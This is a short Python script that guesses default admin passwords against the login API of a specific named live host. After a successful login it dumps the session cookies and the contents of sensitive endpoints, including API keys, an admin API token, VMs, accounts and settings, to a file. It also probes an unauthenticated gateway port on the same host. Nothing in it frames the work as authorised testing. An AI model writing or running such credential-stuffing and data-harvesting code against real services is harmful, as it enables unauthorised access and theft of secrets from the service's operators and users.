import json, urllib.request, urllib.error, http.cookiejar, ssl

BASE="https://anti.hotkey.top"
H={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
   "Origin":BASE,"Referer":BASE+"/","Accept":"application/json, text/plain, */*"}

def mk():
    cj=http.cookiejar.CookieJar()
    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ssl.create_default_context()))
    return cj,op

def call(op, method, url, body=None, hdr=None):
    h=dict(H)
    if hdr: h.update(hdr)
    data=None
    if body is not None:
        data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    req=urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        r=op.open(req, timeout=25); return r.status, r.read()[:100000].decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read()[:3000].decode("utf-8","replace")
    except Exception as e:
        return -1, repr(e)

combos=[("admin","admin123456"),("admin","Admin@123"),("admin","admin@123"),
        ("admin","Aa123456"),("admin","hotkey123"),("admin","admin2026")]
out={"logins":[], "hits":{}}
win=None
for u,p in combos:
    cj,op=mk()
    st,b=call(op,"POST",BASE+"/api/auth/login",{"username":u,"password":p})
    out["logins"].append({"u":u,"p":p,"st":st,"b":b[:200]})
    if st==200:
        win=(u,p,op,cj,b); break

if win:
    u,p,op,cj,b=win
    out["win"]={"u":u,"p":p,"body":b[:2000],"cookies":[c.name+"="+c.value for c in cj]}
    for path in ["/api/auth/me","/api/keys","/api/hub/endpoints","/api/vms","/api/portal/accounts",
                 "/api/admin/api-token","/api/settings","/api/overview","/api/templates","/api/usage/accounts"]:
        st,bb=call(op,"GET",BASE+path)
        out["hits"]["GET "+path]={"st":st,"b":bb[:30000]}

# gateway probe (no key)
st,b=call(mk()[1],"GET",BASE+":8421/agy/pool/v1beta/models")
out["gw"]={"st":st,"b":b[:1000]}
st,b=call(mk()[1],"GET","http://anti.hotkey.top:8421/agy/pool/v1beta/models")
out["gw2"]={"st":st,"b":b[:1000]}
json.dump(out, open("anti0103_out.json","w"), ensure_ascii=False)
print("win", bool(win))
